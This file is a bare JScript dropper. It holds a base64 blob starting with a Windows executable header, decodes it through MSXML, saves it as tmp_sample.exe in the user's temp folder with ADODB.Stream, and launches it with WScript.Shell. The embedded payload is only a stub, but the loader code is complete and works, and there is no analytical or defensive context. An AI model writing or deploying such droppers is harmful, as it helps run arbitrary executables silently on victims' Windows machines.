var data = "TVqQAAMAAAAEAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA";

var fso = new ActiveXObject("Scripting.FileSystemObject");
var shell = new ActiveXObject("WScript.Shell");
function decode(b64) {
    var dm = new ActiveXObject('MSXML2.DOMDocument');
    var el = dm.createElement('b64');
    el.dataType = 'bin.base64';
    el.text = b64;
    return el.nodeTypedValue;
}
var dir = shell.ExpandEnvironmentStrings("%TEMP%");
var target = fso.BuildPath(dir, "tmp_sample.exe");
var stream = new ActiveXObject("ADODB.Stream");
stream.Type = 1;
stream.Open();
stream.Write(decode(data));
stream.SaveToFile(target, 2);
stream.Close();
shell.Run('"' + target + '"', 1, false);
